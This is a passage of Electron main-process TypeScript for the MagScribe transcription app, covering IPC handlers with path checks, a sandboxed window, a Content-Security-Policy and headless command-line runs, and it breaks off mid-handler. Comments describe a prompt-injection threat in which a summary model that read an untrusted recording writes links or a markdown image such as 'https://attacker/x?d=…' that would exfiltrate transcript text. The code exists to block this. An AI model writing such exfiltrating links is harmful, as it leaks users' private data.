import {
  app,
  BrowserWindow,
  type BrowserWindowConstructorOptions,
  clipboard,
  Menu,
  Notification,
  dialog,
  ipcMain,
  nativeTheme,
  net,
  powerSaveBlocker,
  protocol,
  screen,
  session,
  shell,
} from 'electron';
import { execFile, spawn, type ChildProcess } from 'node:child_process';
import { createHash } from 'node:crypto';
import fs from 'node:fs';
import path from 'node:path';
import { pathToFileURL } from 'node:url';
import {
  THEMES,
  type Decoded,
  type ExportedAudio,
  type LocalInfo,
  type SelectedFile,
  type SettingsAnswer,
  type Theme,
  SYSTEM_LANG_ARG,
} from './ipc';
import { parseSaved, type Saved } from './archive';
import {
  checkJob,
  isCliResult,
  outputFiles,
  parseCli,
  plannedNames,
  renderOutput,
  stemOf,
  USAGE,
  type CliJob,
  type CliResult,
} from './cli';
import {
  cancelFfmpeg,
  discardExport,
  discardStaleTemp,
  EXPORT_PREFIX,
  exportAudio,
  extractAudio,
  ffmpegBinary,
  isExport,
  makeTemp,
} from './audio';
import { pickUiLang, setUiLang, t, UI_LANGS, type UiLang } from './i18n';
import { API_CHUNK_S, LOCAL_CHUNK_S, MAX_BROWSER_DECODE, SAMPLE_RATE } from './pcm';
import { AI_TASKS, MAX_PROMPT } from './prompts';
import { cancelEngines, runApi, runTask } from './summary';
import { aiSettings, saveAiSettings } from './aiSettings';
import { API_ROLES, parseUpdate, type AiSettings, type ApiRole } from './api';
import { transcribeApi } from './speech';
import {
  cancelPrepare,
  deleteLocal,
  diarizeLocal,
  localGpu,
  localStates,
  prepareLocal,
  runLocal,
  stopLocal,
  unloadLocal,
} from './local';
import { MODEL_IDS, type ModelId } from './models';
import { LINKS, type LinkId } from './links';
import { loginShellPath } from './executables';
import {
  AUDIO_EXTENSIONS,
  kindOf,
  SUBTITLE_EXTENSIONS,
  TEXT_EXTENSIONS,
  VIDEO_EXTENSIONS,
  type FileKind,
} from './formats';
import { handleSquirrel } from './squirrel';
import { LANG_KEY, parseSettings } from './storage';
import { messageOf, percentLines } from './lib/utils';

// The window is served on a standard, secure scheme of its own rather than file://, so it has a real origin:
// localStorage (theme, language, model, prompts) is keyed by it, and a dev run shares it with the installed app
// (see serveDev). Must be called before `ready`.
const APP_SCHEME = 'app';
const APP_ORIGIN = `${APP_SCHEME}://bundle`;

protocol.registerSchemesAsPrivileged([
  {
    scheme: APP_SCHEME,
    // secure: a secure context, as on https. supportFetchAPI and corsEnabled: the dev server's module scripts.
    privileges: { standard: true, secure: true, supportFetchAPI: true, corsEnabled: true },
  },
]);

// Installing, updating or removing on Windows: shortcuts and the `magscribe` command, then quit (see squirrel.ts).
const squirrel = handleSquirrel();

// The command line, read before `ready` because a run needs a Chromium profile of its own. In dev, argv[1] is the
// app's own folder.
const cli = squirrel ? null : parseCli(process.argv.slice(process.defaultApp ? 2 : 1));
const CLI_PREFIX = 'magscribe-cli-';
// A command-line run is a process of its own, next to the window and to any other run. Chromium keeps the window's
// localStorage and caches locked, so a run keeps its own profile in a temporary folder, removed on the way out; the
// person's settings reach it through settings.json (see storage.ts). The models, engines.json and the keys stay in
// userData, which any number of processes can read. The profile starts with the window's Local State: on Windows it
// holds the key safeStorage encrypts the API keys with, and a fresh one would make a key of its own. It also gets the
// window's spellcheck dictionaries: Chromium loads them as soon as the session exists, and an empty profile would
// fetch them from Google's CDN on every run.
const cliSession = typeof cli === 'object' && cli !== null ? makeTemp(CLI_PREFIX) : null;
if (cliSession !== null) {
  try {
    fs.copyFileSync(path.join(app.getPath('userData'), 'Local State'), path.join(cliSession, 'Local State'));
  } catch {
    // no window has run yet, so no key was made and nothing is encrypted with one
  }
  try {
    fs.cpSync(path.join(app.getPath('userData'), 'Dictionaries'), path.join(cliSession, 'Dictionaries'), {
      recursive: true,
    });
  } catch {
    // the window has not fetched them yet: this run does
  }
  app.setPath('sessionData', cliSession);
}

// Before anything looks a program up: from Finder or the Dock a macOS app gets launchd's bare PATH.
if (process.platform === 'darwin') process.env.PATH = loginShellPath() ?? process.env.PATH;

const MIN_WIDTH = 640;
const MIN_HEIGHT = 520;
const DEFAULT_BOUNDS = { width: 1040, height: 680 };

// The window's own background before the page paints, so a dark theme never flashes white.
const windowBackground = (): string => (nativeTheme.shouldUseDarkColors ? '#141414' : '#ffffff');

type WindowBounds = { width: number; height: number; x?: number; y?: number };

const boundsFile = (): string => path.join(app.getPath('userData'), 'window-state.json');

// A saved position can point at a monitor that is no longer attached — drop it and let Electron center the window.
const isOnSomeDisplay = (x: number, y: number, width: number, height: number): boolean =>
  screen
    .getAllDisplays()
    .some(({ workArea: a }) => x < a.x + a.width && x + width > a.x && y < a.y + a.height && y + height > a.y);

const readBounds = (): WindowBounds => {
  try {
    const saved: unknown = JSON.parse(fs.readFileSync(boundsFile(), 'utf-8'));
    if (typeof saved !== 'object' || saved === null) return DEFAULT_BOUNDS;
    const { width, height, x, y } = saved as Partial<WindowBounds>;
    if (typeof width !== 'number' || typeof height !== 'number') return DEFAULT_BOUNDS;

    const bounds: WindowBounds = { width: Math.max(width, MIN_WIDTH), height: Math.max(height, MIN_HEIGHT) };
    if (typeof x === 'number' && typeof y === 'number' && isOnSomeDisplay(x, y, bounds.width, bounds.height)) {
      bounds.x = x;
      bounds.y = y;
    }
    return bounds;
  } catch {
    return DEFAULT_BOUNDS; // no state yet, or the file is unreadable/corrupted
  }
};

const saveBounds = (window: BrowserWindow): void => {
  try {
    fs.writeFileSync(boundsFile(), JSON.stringify(window.getNormalBounds()));
  } catch {
    // losing the window position is not worth blocking the app from closing
  }
};

let mainWindow: BrowserWindow | null = null;
let working = false;
let closing = false; // a close was asked for and the window is showing its own question
let sleepBlocker: number | null = null;
let inhibitor: ChildProcess | null = null;

/**
 * Keeping the machine awake on Linux, because Chromium's own blocker does not.
 *
 * Measured on KDE/Wayland: `powerSaveBlocker.start()` answers with an id and `isStarted()` says true, while
 * nothing at all is registered — Chromium's Wayland backend hangs the inhibitor off the *focused* surface
 * (`zwp_idle_inhibit_manager`, which logs «Cannot inhibit going idle when no window is focused» and carries
 * on). An hour-long transcription is exactly the work people start and then switch away from, often with the
 * window minimised, so that is the case where the promise has to hold and the one where it did not.
 *
 * logind knows no such condition. `cat` is what keeps the inhibitor alive: it holds our pipe, so when this
 * process dies — cleanly or not — the pipe closes, `cat` ends and the inhibitor goes with it. A crash can
 * therefore not leave a machine that refuses to sleep.
 */
const holdInhibitor = (): void => {
  if (process.platform !== 'linux' || inhibitor !== null) return;

  const child = spawn(
    'systemd-inhibit',
    ['--what=idle:sleep', '--mode=block', '--who=MagScribe', '--why=Transcription in progress', 'cat'],
    { stdio: ['pipe', 'ignore', 'ignore'] },
  );
  // No systemd, no binary, no permission: then the blocker above is all there is, and the run still works.
  const forget = (): void => {
    if (inhibitor === child) inhibitor = null;
  };
  child.on('error', forget);
  child.on('exit', forget);
  inhibitor = child;
};

const releaseInhibitor = (): void => {
  inhibitor?.kill();
  inhibitor = null;
};

/** The renderer tells us when a transcription is in flight; the main process guards the machine around it. */
const setWorking = (value: boolean): void => {
  working = value;

  // A long transcription is unattended work — do not let the machine doze off in the middle of it.
  if (working && sleepBlocker === null) {
    sleepBlocker = powerSaveBlocker.start('prevent-app-suspension');
    holdInhibitor();
  }
  if (!working && sleepBlocker !== null) {
    powerSaveBlocker.stop(sleepBlocker);
    sleepBlocker = null;
    releaseInhibitor();
  }
};

/** The language of the system, out of every one its owner lists. Known only once the app is ready. */
const systemLang = (): UiLang => pickUiLang(app.getPreferredSystemLanguages());

/**
 * A window on our own bundle that cannot leave it. `hash` picks the renderer: `#cli` is the command line's.
 *
 * The preload is attached to every navigation this webContents makes, so a page outside the bundle would get
 * the whole window.api — and with it the claude CLI. The summary is markdown from a model that read an
 * untrusted recording, and react-markdown renders https links as clickable. Nothing here ever needs to leave
 * the bundle, so nothing is allowed to.
 */
const openBundle = (options: BrowserWindowConstructorOptions, hash = ''): BrowserWindow => {
  const window = new BrowserWindow({
    ...options,
    webPreferences: {
      preload: path.join(__dirname, 'preload.cjs'),
      contextIsolation: true,
      nodeIntegration: false,
      sandbox: true, // the default, spelled out: the preload below relies on it
      additionalArguments: [`${SYSTEM_LANG_ARG}${systemLang()}`],
      ...options.webPreferences,
    },
  });

  window.webContents.setWindowOpenHandler(() => ({ action: 'deny' }));
  // Not even within the bundle: a relative link in a summary (`[x](chapter2.md)`) would swap the page for a 404 and
  // take the unsaved results with it. Only the page itself may load again (a dev reload).
  window.webContents.on('will-navigate', (event, url) => {
    if (url !== window.webContents.getURL()) event.preventDefault();
  });

  window.loadURL(`${APP_ORIGIN}/index.html${hash}`);
  return window;
};

const createWindow = () => {
  mainWindow = openBundle({
    ...readBounds(), // no saved x/y -> Electron centers the window itself
    minWidth: MIN_WIDTH,
    minHeight: MIN_HEIGHT,
    show: false, // avoid the white flash: shown on ready-to-show below
    backgroundColor: windowBackground(),
    // The asar holds only the bundle, so the packaged app reads the icon from resources/ (see forge.config.ts).
    icon: app.isPackaged ? path.join(process.resourcesPath, 'icon.png') : path.join(__dirname, '../../assets/icon.png'),
  });

  const window = mainWindow;

  const show = (): void => {
    if (!window.isDestroyed() && !window.isVisible()) window.show();
  };

  window.once('ready-to-show', show);
  // Safety net: with GPU compositing off a hidden window never paints its first frame, so ready-to-show never fires
  // and the app would sit there invisible.
  window.webContents.once('did-finish-load', show);
  window.on('close', (event) => {
    saveBounds(window);
    if (!working) return;

    event.preventDefault();
    // A second click on the system's close button overrides the question, so a renderer that stopped answering
    // can never trap the person inside the app.
    if (closing) {
      setWorking(false);
      window.destroy();
      return;
    }
    closing = true;
    window.webContents.send('close:ask');
  });
  // On macOS the app outlives its window, and so would an ffmpeg, a download or a claude run started from it.
  window.on('closed', cleanup);
  // A crashed renderer has stopped its run; nothing is left to keep the machine awake for.
  window.webContents.on('render-process-gone', () => {
    setWorking(false);
    cleanup();
  });
};

/** Writes and then exits: app.exit does not wait for a pipe, and a cut-off .srt is worse than none. */
const exitWith = (code: number, stream: NodeJS.WriteStream, text: string): void => {
  stream.write(text, () => app.exit(code));
};

const settingsFile = (): string => path.join(app.getPath('userData'), 'settings.json');

/** The window's settings as it last handed them over, for a command-line run; none yet is an empty set. */
const readSettingsFile = (): Record<string, string> => {
  try {
    return parseSettings(JSON.parse(fs.readFileSync(settingsFile(), 'utf-8'))) ?? {};
  } catch {
    return {};
  }
};

/** The whole file in place at once, by a rename: nobody ever reads half of one, and a crash leaves the old one. */
const replaceFile = (target: string, text: string): void => {
  const next = `${target}.${process.pid}`;
  fs.writeFileSync(next, text, { mode: 0o600 });
  fs.renameSync(next, target);
};

// The window's settings after every change, for the command line (see storage.ts). Only the window's own say counts.
ipcMain.on('settings:mirror', (event, raw: unknown) => {
  if (mainWindow === null || event.sender !== mainWindow.webContents) return;
  const settings = parseSettings(raw);
  if (settings === null) return;
  try {
    replaceFile(settingsFile(), JSON.stringify(settings));
  } catch {
    // the command line then runs on the settings handed over before; not worth an error in the window
  }
});

const toStderr = (line: string): void => void process.stderr.write(`${line}\n`);

/** One result file into the job's folder, never over an existing one: whether it was written. */
const writeOut = (target: string, write: (target: string) => void): boolean => {
  try {
    write(target);
    toStderr(t().cli.written(target));
    return true;
  } catch (error) {
    toStderr((error as NodeJS.ErrnoException).code === 'EEXIST' ? t().cli.exists(target) : messageOf(error));
    return false;
  }
};

/**
 * The results into the job's folder, then the audio tracks, one at a time: an export lives only until the next one.
 * True when everything asked for was written.
 */
const writeResults = async (job: CliJob & { out: string }, result: CliResult): Promise<boolean> => {
  let ok = true;
  for (const { name, text } of outputFiles(job, result)) {
    ok = writeOut(path.join(job.out, name), (target) => fs.writeFileSync(target, text, { flag: 'wx' })) && ok;
  }
  if (!job.exportAudio) return ok;
  for (const file of job.files) {
    try {
      const track = await exportAudio(file, percentLines(t().cli.exporting, toStderr));
      const copy = (target: string): void => fs.copyFileSync(track.path, target, fs.constants.COPYFILE_EXCL);
      ok = writeOut(path.join(job.out, `${stemOf(file)}.ogg`), copy) && ok;
    } catch (error) {
      toStderr(messageOf(error));
      ok = false;
    } finally {
      discardExport();
    }
  }
  return ok;
};

/**
 * Runs one command-line job in a hidden window (see headless.ts) and exits: 0 with the result on stdout or in the
 * job's folder, 1 with the reason on stderr — also when some of it failed, a language of the translation, say, and
 * the rest was written. The window runs what a click runs, on a copy of the window's settings.
 */
const runHeadless = (job: CliJob): void => {
  let window: BrowserWindow | null = null;
  let finished = false;

  const finish = (code: number, stream: NodeJS.WriteStream, text: string): void => {
    if (finished) return;
    finished = true;
    cleanup(); // app.exit skips will-quit
    try {
      if (cliSession !== null) fs.rmSync(cliSession, { recursive: true, force: true });
    } catch {
      // Windows keeps the profile's files open until the process is gone: the next start's sweep takes it
    }
    exitWith(code, stream, text);
  };
  const fail = (message: string): void => finish(1, process.stderr, `${message}\n`);

  // Only the hidden window may talk on these; the channels exist in this mode alone.
  const ours = (event: Electron.IpcMainEvent | Electron.IpcMainInvokeEvent): boolean =>
    window !== null && event.sender === window.webContents;

  ipcMain.handle('cli:job', (event) => {
    if (!ours(event)) throw new Error('cli:job: not the command line window');
    return { ...job, settings: readSettingsFile() };
  });
  ipcMain.on('cli:log', (event, line: unknown) => {
    if (ours(event) && !finished) toStderr(String(line));
  });
  ipcMain.on('cli:fail', (event, message: unknown) => {
    if (ours(event)) fail(String(message));
  });
  ipcMain.on('cli:done', (event, result: unknown) => {
    if (!ours(event)) return;
    if (!isCliResult(result)) return fail('cli:done: malformed result');
    const complete = Object.keys(result.failed ?? {}).length === 0;
    if (job.out === null) return finish(complete ? 0 : 1, process.stdout, renderOutput(job.format, result));
    const out = job.out;
    void writeResults({ ...job, out }, result).then(
      (ok) => finish(ok && complete ? 0 : 1, process.stderr, ''),
      (error: unknown) => fail(messageOf(error)),
    );
  });

  setWorking(true); // the same sleep guard a run in the window gets
  window = openBundle({ show: false, webPreferences: { backgroundThrottling: false } }, '#cli');
  window.webContents.on('render-process-gone', (_event, details) => fail(`renderer gone: ${details.reason}`));
};

/**
 * A command-line job, checked before anything runs: every file is there and of a kind the job can take, and none
 * of the results it will write is in its folder already — an hour of transcription should not end in a refusal.
 */
const startCli = (parsed: CliJob): void => {
  const saved = readSettingsFile()[LANG_KEY];
  setUiLang(UI_LANGS.find((lang) => lang === saved) ?? systemLang()); // the window's language
  const job: CliJob = {
    ...parsed,
    files: parsed.files.map((file) => path.resolve(file)),
    out: parsed.out === null ? null : path.resolve(parsed.out),
  };
  for (const file of job.files) {
    try {
      if (!fs.statSync(file).isFile()) throw new Error();
    } catch {
      return exitWith(2, process.stderr, `${t().cli.notAFile(file)}\n`);
    }
  }
  const wrong = checkJob(job);
  if (wrong !== null) return exitWith(2, process.stderr, `${wrong}\n${USAGE}`);
  if (job.exportAudio && ffmpegBinary() === null) return exitWith(1, process.stderr, `${t().error.ffmpegMissing}\n`);
  if (job.out !== null) {
    try {
      fs.mkdirSync(job.out, { recursive: true });
    } catch (error) {
      return exitWith(1, process.stderr, `${messageOf(error)}\n`);
    }
    const out = job.out;
    const taken = plannedNames(job).map((name) => path.join(out, name)).find((target) => fs.existsSync(target));
    if (taken !== undefined) return exitWith(2, process.stderr, `${t().cli.exists(taken)}\n`);
  }
  app.dock?.hide(); // a command-line run is not an app the Dock should bounce for
  runHeadless(job);
};

const rendererRoot = (): string => path.join(__dirname, `../renderer/${MAIN_WINDOW_VITE_NAME}`);

/** Serves the built renderer over app://. Anything resolving outside the bundle directory is refused. */
// What the window actually needs: the bundle itself and the bundled font; models are downloaded by main. The
// point of it is the one real hole — a `![](https://attacker/x?d=…)` in what the model writes back would
// otherwise exfiltrate a slice of the transcript. It goes here and not in a meta tag because index.html is
// also served by the dev server, where react-refresh's inline script would force 'unsafe-inline'.
const CSP = [
  "default-src 'none'",
  "script-src 'self'",
  "style-src 'self' 'unsafe-inline'",
  "img-src 'self' data:",
  "font-src 'self' data:",
  "connect-src 'self'",
  "form-action 'none'",
  "base-uri 'none'",
].join('; ');

const serveBundle = async (request: Request): Promise<Response> => {
  const root = rendererRoot();
  const { pathname } = new URL(request.url);
  const file = path.join(root, decodeURIComponent(pathname));

  // path.join normalises the "..", so this catches both plain and percent-encoded traversal.
  if (file !== root && !file.startsWith(root + path.sep)) return new Response(null, { status: 403 });

  // A missing file rejects instead of answering 404; a rejection here would land in stderr as a bare
  // `net::ERR_FILE_NOT_FOUND`.
  const response = await net.fetch(pathToFileURL(file).toString()).catch(() => null);
  if (response === null) return new Response(null, { status: 404 });
  const headers = new Headers(response.headers);
  headers.set('Content-Security-Policy', CSP);
  return new Response(response.body, { status: response.status, headers });
};

/**
 * A dev run answers app:// from the Vite dev server instead of the bundle. Chromium keys localStorage by origin,
 * so on its own localhost origin a dev window did not see the person's settings; on app://bundle it shares them
 * with the installed app. HMR still works: Vite's client
 * cannot reach a socket on app:// and falls back to the dev server's own address.
 */
const serveDev =
  (devServer: string) =>
  (request: Request): Promise<Response> => {
    const { pathname, search } = new URL(request.url);
    return net.fetch(new URL(`${pathname}${search}`, devServer).toString());
  };

// The renderer never touches the filesystem: it gets a path only from this native dialog.
// Several at once, in the order the dialog hands them over; the window's list puts them in any other.
ipcMain.handle('file:select', async (): Promise<SelectedFile[]> => {
  const { canceled, filePaths } = await dialog.showOpenDialog({
    properties: ['openFile', 'multiSelections'],
    filters: [
      { name: t().filter.video, extensions: VIDEO_EXTENSIONS },
      { name: t().filter.audio, extensions: AUDIO_EXTENSIONS },
      { name: t().filter.subtitles, extensions: SUBTITLE_EXTENSIONS },
      { name: t().filter.text, extensions: TEXT_EXTENSIONS },
    ],
  });
  if (canceled) return [];
  return Promise.all(
    filePaths.map(async (filePath) => ({
      path: filePath,
      name: path.basename(filePath),
      size: (await fs.promises.stat(filePath)).size,
    })),
  );
});

/**
 * A path the window sends: absolute, and a file of a kind the channel works with. The window has its paths from the
 * dialog, a drop or the history, all checked against formats.ts; main holds it to that rather than read whatever
 * a compromised page might name.
 */
const requirePath = (value: unknown, channel: string, kinds: FileKind[]): string => {
  if (typeof value !== 'string' || !path.isAbsolute(value)) throw new Error(`${channel} needs an absolute file path`);
  const kind = kindOf(path.basename(value));
  if (kind === null || !kinds.includes(kind)) throw new Error(`${channel}: not a file it takes`);
  return value;
};

/** A percentage for the window that asked; it may close before the work is done, and then nobody is told. */
const reportTo =
  (sender: Electron.WebContents, channel: string) =>
  (percent: number): void => {
    if (!sender.isDestroyed()) sender.send(channel, percent);
  };

// Both conversions stream their percentage back to the window that asked for them.
ipcMain.handle('audio:extract', (event, filePath: unknown, from: unknown): Promise<Decoded> =>
  extractAudio(
    requirePath(filePath, 'audio:extract', ['media']),
    reportTo(event.sender, 'audio:progress'),
    // Where a resumed run picks up; anything that is not a sane number decodes the file from its start.
    typeof from === 'number' && Number.isFinite(from) && from > 0 ? from : 0,
  ),
);

ipcMain.handle('audio:export', (event, filePath: unknown): Promise<ExportedAudio> =>
  exportAudio(requirePath(filePath, 'audio:export', ['media']), reportTo(event.sender, 'audio:progress')),
);

const requireLanguage = (value: unknown, channel: string): string | null => {
  if (value !== null && (typeof value !== 'string' || !/^[a-z]{2}$/.test(value))) {
    throw new Error(`${channel}: malformed language`);
  }
  return value;
};

/** One piece as the window cut it: samples, and no longer than the piece main agreed to for that engine. */
const requireSamples = (value: unknown, maxSeconds: number, channel: string): Float32Array => {
  if (!(value instanceof Float32Array) || value.length === 0 || value.length > maxSeconds * SAMPLE_RATE) {
    throw new Error(`${channel} needs at most one piece of samples`);
  }
  return value;
};

// One piece of the recording to the transcription API (a stop goes through engines:cancel, like a summary's).
ipcMain.handle('speech:run', (_event, samples: unknown, language: unknown) =>
  transcribeApi(requireSamples(samples, API_CHUNK_S, 'speech:run'), requireLanguage(language, 'speech:run')),
);

const requireModel = (value: unknown, channel: string): ModelId => {
  if (!MODEL_IDS.includes(value as ModelId)) throw new Error(`${channel}: unknown model`);
  return value as ModelId;
};

// The local engine (local.ts). Its download reports to the window that asked for it. A binding that fails to load
// counts as no card here: the window still learns what is on disk, and `local:prepare` reports the real error.
ipcMain.handle('local:info', async (): Promise<LocalInfo> => ({
  states: await localStates(),
  gpu: await localGpu().catch(() => false),
}));
ipcMain.handle('local:prepare', (event, id: unknown): Promise<string> =>
  prepareLocal(requireModel(id, 'local:prepare'), reportTo(event.sender, 'local:progress')),
);
ipcMain.on('local:unload', () => {
  cancelPrepare();
  unloadLocal();
});
ipcMain.handle('local:delete', (_event, id: unknown): Promise<void> => deleteLocal(requireModel(id, 'local:delete')));
// One piece through the loaded model; a stop goes through local:stop.
ipcMain.handle('local:run', (_event, samples: unknown, language: unknown) =>
  runLocal(requireSamples(samples, LOCAL_CHUNK_S, 'local:run'), requireLanguage(language, 'local:run')),
);
ipcMain.on('local:stop', stopLocal);
// Who speaks when, over a whole file at once; the speaker model's first download reports to the window that asked.
ipcMain.handle('local:diarize', (event, samples: unknown, download: unknown) =>
  diarizeLocal(
    requireSamples(samples, Infinity, 'local:diarize'),
    download === true,
    reportTo(event.sender, 'speakers:progress'),
  ),
);

// Subtitles and text the window opens as they are; a few MB is hours of subtitles, and a huge log would only freeze
// the text panel.
const MAX_DOCUMENT = 5 * 1024 * 1024;

// Without ffmpeg the window decodes the file itself, with the browser's decoder, and for that it needs the
// bytes. Only as far as that decoder can reasonably go: it holds the whole thing in memory at once.
ipcMain.handle('file:bytes', async (_event, filePath: unknown): Promise<Buffer> => {
  const target = requirePath(filePath, 'file:bytes', ['media', 'subtitles', 'text']);
  const { size } = await fs.promises.stat(target);
  if (kindOf(target) !== 'media' && size > MAX_DOCUMENT) throw new Error(t().error.documentTooBig(MAX_DOCUMENT >> 20));
  if (size > MAX_BROWSER_DECODE) throw new Error('too large to decode without ffmpeg');
  return fs.promises.readFile(target);
});

// Where the last save went. Without it every dialog opens in ~/Downloads, however many times in a row the
// person has picked another folder.
const saveDirFile = (): string => path.join(app.getPath('userData'), 'save-dir.txt');
let saveDir: string | null | undefined; // undefined: not read from disk yet

const readSaveDir = (): string | null => {
  if (saveDir !== undefined) return saveDir;

  try {
    const saved = fs.readFileSync(saveDirFile(), 'utf-8').trim();
    // The folder may have been renamed or removed since; the dialog then falls back to the system's choice.
    saveDir = saved !== '' && path.isAbsolute(saved) && fs.statSync(saved).isDirectory() ? saved : null;
  } catch {
    saveDir = null;
  }
  return saveDir;
};

const rememberSaveDir = (target: string): void => {
  saveDir = path.dirname(target);
  try {
    fs.writeFileSync(saveDirFile(), saveDir, 'utf-8');
  } catch {
    // losing it only costs the next dialog its starting folder
  }
};

/** Save dialog; null when the user cancels. It opens where the last save landed. */
const askWhereToSave = async (
  suggestedName: unknown,
  fallback: string,
  filter: Electron.FileFilter,
): Promise<string | null> => {
  const name = typeof suggestedName === 'string' ? suggestedName : fallback;
  const directory = readSaveDir();

  const { canceled, filePath } = await dialog.showSaveDialog({
    defaultPath: directory === null ? name : path.join(directory, name),
    filters: [filter],
  });
  if (canceled || !filePath) return null;

  rememberSaveDir(filePath);
  return filePath;
};

ipcMain.handle('file:save', async (_event, text: unknown, suggestedName: unknown): Promise<boolean> => {
  if (typeof text !== 'string') throw new Error('file:save needs text');

  // The renderer saves .txt and .srt through this one channel, so the dialog filter follows the name it suggested.
  const suffix = typeof suggestedName === 'string' ? path.extname(suggestedName).slice(1).toLowerCase() : '';
  const extension = /^[a-z0-9]{1,8}$/.test(suffix) ? suffix : 'txt';

  const target = await askWhereToSave(suggestedName, `transcript.${extension}`, {
    name: extension.toUpperCase(),
    extensions: [extension],
  });
  if (target === null) return false;

  await fs.promises.writeFile(target, text, 'utf-8');
  return true;
});

/**
 * A folder for many files at once (the translations), opened where the last save landed. The names come from the
 * renderer, so each must be a bare file name; a file already there is replaced only after the user says so.
 */
ipcMain.handle('files:save', async (_event, files: unknown): Promise<number | null> => {
  if (!Array.isArray(files) || files.length === 0) throw new Error('files:save needs files');
  const checked = files.map((entry: unknown) => {
    const { name, text } = (entry ?? {}) as { name?: unknown; text?: unknown };
    if (typeof name !== 'string' || typeof text !== 'string' || name !== path.basename(name) || /^\.*$/.test(name)) {
      throw new Error('files:save: a file needs a bare name and text');
    }
    return { name, text };
  });

  const directory = readSaveDir();
  const { canceled, filePaths } = await dialog.showOpenDialog({
    properties: ['openDirectory', 'createDirectory'],
    ...(directory !== null && { defaultPath: directory }),
  });
  if (canceled || filePaths.length === 0) return null;
  const [folder] = filePaths;

  const taken = checked.filter(({ name }) => fs.existsSync(path.join(folder, name)));
  if (taken.length > 0) {
    const { response } = await dialog.showMessageBox({
      type: 'question',
      buttons: [t().filesDialog.replace, t().filesDialog.cancel],
      defaultId: 1,
      cancelId: 1,
      message: t().filesDialog.title(taken.length),
      detail: taken.map(({ name }) => name).join('\n'),
    });
    if (response !== 0) return null;
  }

  for (const { name, text } of checked) await fs.promises.writeFile(path.join(folder, name), text, 'utf-8');
  rememberSaveDir(path.join(folder, checked[0].name));
  return checked.length;
});

// The runs kept on disk (archive.ts). A key is the entry's file paths, so its hash names the file: whatever the window
// sends, it stays in this folder. Synchronous on purpose: a save, a list and a delete happen in the order asked.
const transcriptFile = (key: unknown): string => {
  if (typeof key !== 'string' || key === '') throw new Error('transcripts: a run needs a key');
  const name = createHash('sha256').update(key).digest('hex');
  return path.join(app.getPath('userData'), 'transcripts', `${name}.json`);
};

const requireKeys = (keys: unknown): unknown[] => {
  if (!Array.isArray(keys)) throw new Error('transcripts: needs a list of keys');
  return keys;
};

ipcMain.handle('transcripts:save', (_event, key: unknown, raw: unknown): void => {
  const target = transcriptFile(key);
  const run = parseSaved(raw);
  if (run === null) throw new Error('transcripts:save needs a finished run');
  fs.mkdirSync(path.dirname(target), { recursive: true, mode: 0o700 });
  replaceFile(target, JSON.stringify(run));
});

ipcMain.handle('transcripts:read', (_event, key: unknown): Saved | null => {
  const target = transcriptFile(key);
  try {
    return parseSaved(JSON.parse(fs.readFileSync(target, 'utf-8')));
  } catch {
    return null; // never kept, or damaged: the window offers the run again
  }
});

ipcMain.handle('transcripts:list', (_event, keys: unknown): unknown[] =>
  requireKeys(keys).filter((key) => fs.existsSync(transcriptFile(key))),
);

ipcMain.handle('transcripts:delete', (_event, keys: unknown): void =>
  requireKeys(keys).forEach((key) => fs.rmSync(transcriptFile(key), { force: true })),
);

ipcMain.handle('audio:save', async (_event, fromPath: unknown, suggestedName: unknown): Promise<boolean> => {
  // Only the track we just produced may be copied out — the renderer never gets to name arbitrary sources.
  if (typeof fromPath !== 'string' || !isExport(fromPath)) throw new Error('audio:save: unknown source file');

  const target = await askWhereToSave(suggestedName, 'audio.ogg', { name: 'OGG (Opus)', extensions: ['ogg'] });
  if (target === null) return false;

  await fs.promises.copyFile(fromPath, target);
  return true;
});

// The renderer cannot do this itself: its preload is sandboxed, and a sandboxed preload gets only a subset of
// electron (ipcRenderer, contextBridge, webFrame, webUtils, nativeImage, crashReporter) — no clipboard module.
ipcMain.handle('clipboard:write', async (_event, text: unknown): Promise<boolean> => {
  if (typeof text !== 'string') throw new Error('clipboard:write needs text');

  await clipboard.writeText(text); // async since Electron 44, modelled on the W3C API
  // Read it back: on Wayland the selection belongs to whoever claimed it last, so a write can quietly not stick.
  return (await clipboard.readText()) === text;
});

ipcMain.on('theme:set', (_event, theme: unknown) => {
  if (!THEMES.includes(theme as Theme)) return;
  nativeTheme.themeSource = theme as Theme;
  mainWindow?.setBackgroundColor(windowBackground());
});

// Stopping a run: the engine's piece stops on its own channel, this kills the conversion it may be sitting in.
ipcMain.on('audio:cancel', cancelFfmpeg);

// The answer to that question. Anything but a clear yes leaves the window alone.
ipcMain.on('close:answer', (_event, quit: unknown) => {
  if (!closing) return; // an answer to a question nobody asked destroys a window mid-run
  closing = false;
  if (quit !== true || mainWindow === null) return;

  setWorking(false);
  saveBounds(mainWindow);
  mainWindow.destroy();
});

ipcMain.on('work:working', (_event, value: unknown) => setWorking(value === true));

// The window's own choice, which may differ from the system locale main started with.
ipcMain.on('lang:set', (_event, lang: unknown) => {
  if (!UI_LANGS.includes(lang as UiLang)) return;
  setUiLang(lang as UiLang);
  setMenu();
});

ipcMain.on('notify', (_event, title: unknown, body: unknown) => {
  if (!Notification.isSupported()) return;

  const notification = new Notification({ title: String(title), body: String(body) });
  notification.on('click', () => mainWindow?.show());
  notification.show();
});

ipcMain.handle('ai:run', (_event, raw: unknown, transcript: unknown, prompt: unknown): Promise<string> => {
  const task = AI_TASKS.find((value) => value === raw);
  if (!task) throw new Error(`ai:run: unknown task ${String(raw)}`);
  if (typeof transcript !== 'string' || transcript.trim().length === 0) throw new Error('ai:run needs a transcript');

  // The prompt comes from a text box in the settings window: anything odd falls back to the built-in one.
  const edited = typeof prompt === 'string' && prompt.trim().length > 0 ? prompt.trim() : undefined;
  if (edited !== undefined && edited.length > MAX_PROMPT) throw new Error('ai:run: prompt is too long');

  return runTask(task, transcript, edited);
});

// A run the window stopped waiting for — on the summary engine or the transcription API; the handlers above reject
// and the window drops that unread.
ipcMain.on('engines:cancel', cancelEngines);

// The engine behind ai:run. The window gets the settings without the key, and a failed save comes back as words
// to show next to the form rather than as a rejection Electron would wrap in its own «Error invoking…» prefix.
ipcMain.handle('ai:settings', (): AiSettings => aiSettings());
ipcMain.handle('ai:settings:set', async (_event, update: unknown): Promise<SettingsAnswer> => {
  try {
    return { settings: await saveAiSettings(parseUpdate(update)) };
  } catch (error) {
    return { error: messageOf(error) };
  }
});

// «Перевірити» under one API: one real request through the same code as the work itself — a second of silence to
// the transcription (which also shows whether the model sends timestamps), a one-word chat to the summary. The
// error is the same sentence the work would have shown, or null when it answered; the role comes from the window,
// so it is checked against the two there are.
ipcMain.handle('ai:check', async (_event, raw: unknown): Promise<string | null> => {
  const role = API_ROLES.find((value) => value === raw);
